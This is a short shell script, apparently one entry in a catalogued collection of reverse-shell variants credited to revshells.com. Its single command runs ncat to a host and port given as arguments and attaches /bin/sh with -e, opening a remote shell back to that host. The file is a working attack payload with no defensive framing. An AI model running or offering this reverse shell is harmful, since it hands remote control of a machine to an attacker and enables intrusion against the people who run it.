#!/bin/sh
# @file ncat-exec.sh
# @brief Ncat starts sh on pipes and carries the bytes itself.
# @author Santiago Caicedo
#
# source: revshells.com, ncat -e
# mode: reverse-tcp
# needs: ncat
# expect: none
# gap: R2

exec ncat "$1" "$2" -e /bin/sh
